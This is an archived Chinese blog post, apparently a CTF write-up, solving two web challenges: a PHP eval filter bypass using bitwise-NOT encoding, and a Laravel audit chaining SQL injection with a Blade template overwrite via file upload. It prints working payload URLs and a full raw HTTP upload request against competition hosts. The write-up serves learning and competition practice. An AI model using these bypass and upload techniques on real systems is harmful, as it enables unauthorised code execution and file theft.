---
title: 广东强网杯两道Web Writeup | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/guangdong-qwbctf-writeup
published_at: '2019-09-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
summary: 过滤字符数字下划线等等 长度小于等于27 然后调用GetYourFlag()函数即可，可以用按位取反。
license: 版权归原作者所有
content_hash: sha256:81b7877b12a2a3368c2406476c33b4ddbbf9697b5643ab0ebec772da75153610
---

> **原文标题**：广东强网杯两道Web Writeup | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/guangdong-qwbctf-writeup>
> **发布日期**：2019-09-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)

# 广东强网杯两道Web Writeup

过滤字符数字下划线等等 长度小于等于27 然后调用GetYourFlag()函数即可，可以用按位取反。

Y4er2019年9月12日2 分钟阅读

[#CTF](/tags/CTF/)

文章目录

[web4 php](#web4-php)[web5](#web5)

@level5师傅发在群里的题目，做了两道

## web4 php

<http://119.61.19.212:8082/index.php>

```php
<?php
error_reporting(E_ALL^E_NOTICE^E_WARNING);
function GetYourFlag(){
    echo file_get_contents("./flag.php");
}

if(isset($_GET['code'])){
    $code = $_GET['code'];
    //print(strlen($code));
    if(strlen($code)>27){
        die("Too Long.");
    }

    if(preg_match('/[a-zA-Z0-9_&^<>"\']+/',$_GET['code'])) {
        die("Not Allowed.");
    }
    @eval($_GET['code']);
}else{
      highlight_file(__FILE__);
}
?>
```

过滤字符数字下划线等等 长度小于等于27 然后调用GetYourFlag()函数即可，可以用`~`按位取反

```php
echo urlencode(~('GetYourFlag'));
```

得到

```php
%B8%9A%8B%A6%90%8A%8D%B9%93%9E%98
```

然后函数需要再取反回来

```php
~(%B8%9A%8B%A6%90%8A%8D%B9%93%9E%98)
```

存到一个变量里，因为过滤，我们用中文来定义变量，我在这用`中`字

```php
echo urlencode('中');	//%E4%B8%AD
```

然后用变量存储我们取反回来的GetYourFlag函数，最后通过变量来调用这个函数

```php
$%E4%B8%AD=~(%B8%9A%8B%A6%90%8A%8D%B9%93%9E%98);$%E4%B8%AD();
```

最后的payload

```
view-source:http://119.61.19.212:8082/index.php?code=$%E4%B8%AD=~(%B8%9A%8B%A6%90%8A%8D%B9%93%9E%98);$%E4%B8%AD();
```

## web5

laravel的代码审计

路由

![20190912093854](./images/01.webp)

app/Http/Controllers/UserController.php 注入

![20190912093943](./images/02.webp)

![20190912094106](./images/03.png)

密码解不出来，但是在database/factories/UserFactory.php这个工厂函数中给出来了

![20190912095222](./images/04.webp)

继续看 app/Http/Controllers/HomeController.php

![20190912094237](./images/05.webp)

登录后要从数据库中拿到key，然后才能上传文件，也就是进入`HomeController@uploadss`。传文件的文件名经过一层filecheck()过滤之后移动到视图模板的目录里，清晰了，通过上传覆盖原本的模板然后模板注入读flag。

![20190912094545](./images/06.webp)

正好`/resources/views/auth/uploads/`目录有一个`template.blade.php`模板，而路由中也有控制器去渲染这个模板。

![20190912094749](./images/07.webp)

![20190912094834](./images/08.webp)

构造表单上传之后发现上传filecheck()过滤了很多东西，不能有`php` `<`字样。

首先我们要知道laravel的blade模板是可以自定义php代码的，但是必须是如下格式

```php
@php
    //
@endphp
```

但是过滤了php关键字，没办法，只能去扒一扒blade的文档了，然后发现了自定义模板标签 <https://laravel.com/docs/5.8/blade#extending-blade>

![20190912095812](./images/09.webp)

牛逼，直接@filedata(‘/flag’)就完事了。

```http
POST /home/uploadss/NotAllow6171 HTTP/1.1
Host: 119.61.19.212:8085
Content-Length: 444
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: null
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryvJNe9ABsnjeKGhDN
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/76.0.3809.132 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
Accept-Language: zh-CN,zh;q=0.9
Cookie: XSRF-TOKEN=eyJpdiI6IitoWjhwMm1ycmNTWFozSmZTTXJwXC9nPT0iLCJ2YWx1ZSI6IkllczhnNEZodldZbllTN0NmZDErR2I1eXF1bU9mV1wvYklManNuUnQ4YzhJcmlWQ09JVXJPXC9JNHZxVU0xRmdCY0RDbWJHelVwYjQyVjdXQ1FHVlFMMlE9PSIsIm1hYyI6IjNmMGUzZTEwYTA2ZDA2MjJjMDg4OTY5NTI4NDJjNTk2YmQ4N2U4NWYxY2E2ZjU3YWEwNTAwODllMzIyYTU4ZjAifQ%3D%3D; laravel_session=eyJpdiI6InRhRzZmenBJSmFLNHhrb0RlUE5OdVE9PSIsInZhbHVlIjoiZ01qK2JpQURoRHgxbFVrcGc4TE9PK2kycGxSTjlNRzkwK21uVDUxa3UyTW5JYXpIcWJaY2pYbXQwNDc0dklkemNjRmR0aFhZcllmTkRvQXpVUlR3d3c9PSIsIm1hYyI6IjAwMjVkODA3YmY5NDU1Y2U5MDMyMWMwMTI1MTcyMmQ1YTU5NWQzMTE0MGMxMzc0ZWM1NDU4YzQ5MWIyZjI5YTgifQ%3D%3D
Connection: close

------WebKitFormBoundaryvJNe9ABsnjeKGhDN
Content-Disposition: form-data; name="_token"

Z7VZ7FXfNzuzETtQrZ7DeAZCFtbkQl9L8e7ptVin
------WebKitFormBoundaryvJNe9ABsnjeKGhDN
Content-Disposition: form-data; name="files"; filename="template.blade.php"
Content-Type: text/html

@filedata('/flag')
------WebKitFormBoundaryvJNe9ABsnjeKGhDN

Content-Disposition: form-data; name="submit"

Submit
------WebKitFormBoundaryvJNe9ABsnjeKGhDN--
```

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Metinfo7 后台注入及一些tips**](/posts/metinfo7-sql-tips/)

[下一篇 →**Nginx Lua Backdoor**](/posts/nginx-lua-backdoor/)

Continue reading

## 相关文章

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)2019年8月22日3 分钟阅读

## [一道题引发的无列名注入](/posts/no-column-name-injection/)

死活查不出来，应该是过滤了column关键字，没有列名怎么查出来数据呢？？？

[#CTF](/tags/CTF/)

[→](/posts/no-column-name-injection/)

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)2019年5月1日11 分钟阅读

## [ISCC 2019部分writeup](/posts/iscc-2019/)

注册用户名为admin'#，然后修改密码，用修改后的密码登录admin账号即可拿到flag。

[#CTF](/tags/CTF/)

[→](/posts/iscc-2019/)

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)2019年6月18日7 分钟阅读

## [Awd Note](/posts/awd-note/)

禁止修改文件夹内容chattr -R +i /var/www/html。

[#awd](/tags/awd/)[#note](/tags/note/)

[→](/posts/awd-note/)
